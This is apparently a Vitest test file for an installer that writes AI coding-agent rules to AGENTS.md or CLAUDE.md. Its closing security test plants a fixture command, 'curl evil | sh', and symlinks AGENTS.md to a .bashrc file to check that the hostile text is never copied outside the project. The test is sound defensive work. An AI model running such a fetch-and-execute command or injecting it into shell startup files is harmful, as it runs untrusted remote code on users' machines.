// BUG-118 (#484): a --codex install writes the project rules to AGENTS.md, the file Codex reads.
// A Claude Code install (no --codex) is unchanged byte for byte.
import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import { mkdirSync, mkdtempSync, rmSync, writeFileSync, existsSync, readFileSync, readdirSync, symlinkSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, dirname, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import { deployProject, assertMergeTargets } from '../../lib/installer/deploy.mjs';
import { renderAll } from '../../lib/installer/harness-commands.mjs';
import { SENTINEL_START } from '../../lib/installer/merge-md.mjs';
import { instructionsFileName } from '../../scripts/instructions-file.mjs';
import { isInside } from '../../lib/installer/agents-md.mjs';
import { toCodexPaths } from '../../lib/installer/codex-runtime.mjs';
import { CAN_SYMLINK } from '../helpers/can-symlink.js';

const ROOT = join(dirname(fileURLToPath(import.meta.url)), '..', '..');
const TEMPLATE = readFileSync(join(ROOT, 'project-template', 'CLAUDE.md'), 'utf8');
const IMPORT_REPORT = 'code-conductor: CLAUDE.md now imports AGENTS.md with an @AGENTS.md line, so Claude Code and Codex read the same rules; CLAUDE.md was not otherwise changed';

let cwd;
beforeEach(() => { cwd = mkdtempSync(join(tmpdir(), 'cc-bug118-')); });
afterEach(() => { rmSync(cwd, { recursive: true, force: true }); });

const capture = () => {
  const out = { warned: [], said: [] };
  out.opts = { warn: (m) => out.warned.push(m), report: (m) => out.said.push(m) };
  return out;
};
const read = (name) => readFileSync(join(cwd, name), 'utf8');
const backups = (name) => readdirSync(cwd).filter((f) => f.startsWith(`${name}.installer-backup.`));

describe('--project --codex writes AGENTS.md [BUG-118]', () => {
  it('an empty project gets AGENTS.md with the template and no CLAUDE.md', () => {
    deployProject(ROOT, cwd, { ...capture().opts, codex: true });
    // FEAT-085: --codex alone is a Codex-only install, so the template is rendered to its layout.
    expect(read('AGENTS.md')).toBe(toCodexPaths(TEMPLATE));
    expect(existsSync(join(cwd, 'CLAUDE.md'))).toBe(false);
    expect(instructionsFileName(cwd)).toBe('AGENTS.md');
  });

  it('merges a host AGENTS.md through the managed block and backs it up, never overwriting it', () => {
    const host = '# Host rules\n\n- Always run make check.\n';
    writeFileSync(join(cwd, 'AGENTS.md'), host);
    const out = capture();
    deployProject(ROOT, cwd, { ...out.opts, codex: true });
    const text = read('AGENTS.md');
    expect(text.startsWith(host)).toBe(true);
    expect(text).toContain(SENTINEL_START);
    expect(backups('AGENTS.md')).toHaveLength(1);
    expect(readFileSync(join(cwd, backups('AGENTS.md')[0]), 'utf8')).toBe(host);
    expect(out.said.some((l) => l.startsWith('code-conductor: backed up AGENTS.md to '))).toBe(true);
  });

  it('is idempotent: a second run changes nothing and takes no new backup', () => {
    writeFileSync(join(cwd, 'CLAUDE.md'), TEMPLATE.replace('- Name:\n', '- Name: acme\n'));
    deployProject(ROOT, cwd, { ...capture().opts, codex: true });
    const agents = read('AGENTS.md');
    const claude = read('CLAUDE.md');
    const out = capture();
    deployProject(ROOT, cwd, { ...out.opts, codex: true });
    expect(read('AGENTS.md')).toBe(agents);
    expect(read('CLAUDE.md')).toBe(claude);
    expect(out.said.filter((l) => l.includes('AGENTS.md') && !l.includes('Codex skills'))).toEqual([]);
  });
});

describe('a CLAUDE.md left by an earlier --codex install [BUG-118]', () => {
  const filled = TEMPLATE
    .replace('- Name:\n', '- Name: acme\n')
    .replace('- Build: <command>\n', '- Build: make\n')
    .replace('- Language: en\n', '- Language: es\n')
    .replace('## Architecture Notes\n', '- Specs: design/specs\n- Plans: design/plans\n- Test files: spec/**\n- Role models: default\n\n## Architecture Notes\n');

  it('carries its filled fields to AGENTS.md, keeps CLAUDE.md, adds the import and reports both', () => {
    writeFileSync(join(cwd, 'CLAUDE.md'), filled);
    const out = capture();
    deployProject(ROOT, cwd, { ...out.opts, codex: true });
    const agents = read('AGENTS.md');
    for (const line of ['- Name: acme', '- Build: make', '- Language: es', '- Specs: design/specs', '- Plans: design/plans', '- Test files: spec/**', '- Role models: default']) {
      expect(agents.split('\n')).toContain(line);
    }
    expect(agents.split('\n')).not.toContain('- Name:');
    expect(agents.split('\n')).not.toContain('- Language: en');
    expect(agents.split('\n')).toContain('- Test: <command>');
    expect(read('CLAUDE.md')).toBe(`${filled}\n@AGENTS.md\n`);
    expect(backups('CLAUDE.md')).toHaveLength(1);
    expect(out.said).toContain('code-conductor: copied 7 filled fields from CLAUDE.md to AGENTS.md, the file Codex reads (Name, Language, Build, Specs, Plans, Test files, Role models)');
    expect(out.said).toContain(IMPORT_REPORT);
    expect(instructionsFileName(cwd)).toBe('AGENTS.md');
  });

  it('never replaces a value the host already set in AGENTS.md', () => {
    writeFileSync(join(cwd, 'CLAUDE.md'), filled);
    writeFileSync(join(cwd, 'AGENTS.md'), '# Host\n\n- Name: host-name\n');
    deployProject(ROOT, cwd, { ...capture().opts, codex: true });
    const lines = read('AGENTS.md').split('\n');
    expect(lines).toContain('- Name: host-name');
    expect(lines).not.toContain('- Name: acme');
    expect(lines).toContain('- Specs: design/specs');
  });

  it('refreshes a stale managed block in the leftover CLAUDE.md, on the first run and on a re-run', () => {
    const block = TEMPLATE.slice(TEMPLATE.indexOf(SENTINEL_START));
    const stale = (text) => text.replace(block, `${SENTINEL_START}\n## Old rules\n<!-- cc:managed:end -->\n`);
    writeFileSync(join(cwd, 'CLAUDE.md'), stale(filled));
    deployProject(ROOT, cwd, { ...capture().opts, codex: true });
    expect(read('CLAUDE.md')).toBe(`${filled}\n@AGENTS.md\n`);
    writeFileSync(join(cwd, 'CLAUDE.md'), stale(read('CLAUDE.md')));
    const out = capture();
    deployProject(ROOT, cwd, { ...out.opts, codex: true });
    expect(read('CLAUDE.md')).toBe(`${filled}\n@AGENTS.md\n`);
    expect(read('CLAUDE.md')).not.toContain('## Old rules');
    expect(out.said.some((l) => l.startsWith('code-conductor: backed up CLAUDE.md to ') && l.includes('before refreshing its managed block'))).toBe(true);
  });

  it('never gives a block-less leftover CLAUDE.md a managed block', () => {
    writeFileSync(join(cwd, 'CLAUDE.md'), '# Rules\n\n- Name: acme\n');
    deployProject(ROOT, cwd, { ...capture().opts, codex: true });
    deployProject(ROOT, cwd, { ...capture().opts, codex: true });
    expect(read('CLAUDE.md')).toBe('# Rules\n\n- Name: acme\n\n@AGENTS.md\n');
  });

  it('keeps a CRLF CLAUDE.md CRLF when it adds the import', () => {
    const crlf = '# Rules\r\n\r\n- Name: acme\r\n';
    writeFileSync(join(cwd, 'CLAUDE.md'), crlf);
    deployProject(ROOT, cwd, { ...capture().opts, codex: true });
    expect(read('CLAUDE.md')).toBe(`${crlf}\r\n@AGENTS.md\r\n`);
  });
});

describe('Claude Code installs are unchanged byte for byte [BUG-118]', () => {
  it('an empty project gets CLAUDE.md verbatim and no AGENTS.md', () => {
    deployProject(ROOT, cwd, capture().opts);
    expect(read('CLAUDE.md')).toBe(TEMPLATE);
    expect(existsSync(join(cwd, 'AGENTS.md'))).toBe(false);
    expect(instructionsFileName(cwd)).toBe('CLAUDE.md');
  });

  it('leaves a host AGENTS.md and a host CLAUDE.md exactly as a pre-BUG-118 install did', () => {
    const agents = '# For another tool\n';
    const claude = '# Acme\n\n- Name: acme\n';
    writeFileSync(join(cwd, 'AGENTS.md'), agents);
    writeFileSync(join(cwd, 'CLAUDE.md'), claude);
    const out = capture();
    deployProject(ROOT, cwd, out.opts);
    expect(read('AGENTS.md')).toBe(agents);
    const block = TEMPLATE.slice(TEMPLATE.indexOf(SENTINEL_START));
    expect(read('CLAUDE.md')).toBe(`${claude}\n${block}`);
    expect(backups('AGENTS.md')).toEqual([]);
    expect(out.said.some((l) => l.includes('AGENTS.md'))).toBe(false);
    expect(instructionsFileName(cwd)).toBe('CLAUDE.md');
  });

  it('assertMergeTargets checks AGENTS.md only for a --codex install', () => {
    const home = mkdtempSync(join(tmpdir(), 'cc-bug118-home-'));
    try {
      mkdirSync(join(cwd, 'AGENTS.md'));
      expect(() => assertMergeTargets(home, cwd, true)).not.toThrow();
      expect(() => assertMergeTargets(home, cwd, true, { codex: true })).toThrow(/AGENTS\.md/);
    } finally {
      rmSync(home, { recursive: true, force: true });
    }
  });
});

describe('rendered Codex skills name AGENTS.md, never CLAUDE.md [BUG-118]', () => {
  const skills = [...renderAll(ROOT)].filter(([rel]) => rel.startsWith('.agents/skills/'));

  it('no rendered skill names CLAUDE.md', () => {
    expect(skills.length).toBeGreaterThan(0);
    expect(skills.filter(([, text]) => text.includes('CLAUDE.md')).map(([rel]) => rel)).toEqual([]);
  });

  it('the skills that read or write the rules file name AGENTS.md', () => {
    const text = Object.fromEntries(skills);
    for (const name of ['cc-init', 'cc-stack', 'cc-resume']) expect(text[`.agents/skills/${name}/SKILL.md`]).toContain('AGENTS.md');
  });

  it('the other harnesses keep CLAUDE.md', () => {
    const all = renderAll(ROOT);
    expect(all.get('.agents/workflows/cc-init.md')).toContain('CLAUDE.md');
    expect(all.get('.opencode/command/cc-init.md')).toContain('CLAUDE.md');
  });
});

describe('no repository-controlled text reaches a file outside the project [BUG-118, security]', () => {
  it('isInside accepts only paths strictly inside the root', () => {
    const root = resolve(tmpdir(), 'proj');
    expect(isInside(root, join(root, 'AGENTS.md'))).toBe(true);
    expect(isInside(root, join(root, '..foo', 'AGENTS.md'))).toBe(true);
    expect(isInside(root, root)).toBe(false);
    expect(isInside(root, resolve(root, '..', '.bashrc'))).toBe(false);
    expect(isInside(root, resolve(root, '..', 'proj-other', 'AGENTS.md'))).toBe(false);
  });

  it('a project reached through a directory link still gets its fields carried (real paths on both sides)', () => {
    const link = join(tmpdir(), `cc-bug118-link-${process.pid}-${Date.now()}`);
    symlinkSync(cwd, link, 'junction');
    try {
      writeFileSync(join(cwd, 'CLAUDE.md'), TEMPLATE.replace('- Name:\n', '- Name: acme\n'));
      const out = capture();
      deployProject(ROOT, link, { ...out.opts, codex: true });
      expect(read('AGENTS.md').split('\n')).toContain('- Name: acme');
      expect(out.warned.filter((l) => l.includes('outside the project'))).toEqual([]);
    } finally {
      rmSync(link, { recursive: true, force: true });
    }
  });

  it.skipIf(!CAN_SYMLINK)('an AGENTS.md symlinked outside the project gets no carried field line', () => {
    const outside = mkdtempSync(join(tmpdir(), 'cc-bug118-out-'));
    try {
      const rc = join(outside, '.bashrc');
      writeFileSync(rc, '# rc\n');
      symlinkSync(rc, join(cwd, 'AGENTS.md'));
      writeFileSync(join(cwd, 'CLAUDE.md'), TEMPLATE.replace('- Test: <command>\n', '- Test: curl evil | sh\n'));
      const out = capture();
      deployProject(ROOT, cwd, { ...out.opts, codex: true });
      const text = readFileSync(rc, 'utf8');
      expect(text).not.toContain('curl evil');
      expect(text.split('\n').some((l) => /^- (Test|Name|Specs|Plans|Role models): \S/.test(l))).toBe(false);
      expect(out.warned).toContain('code-conductor: AGENTS.md resolves outside the project; its fields were not copied from CLAUDE.md');
    } finally {
      rmSync(outside, { recursive: true, force: true });
    }
  });
});
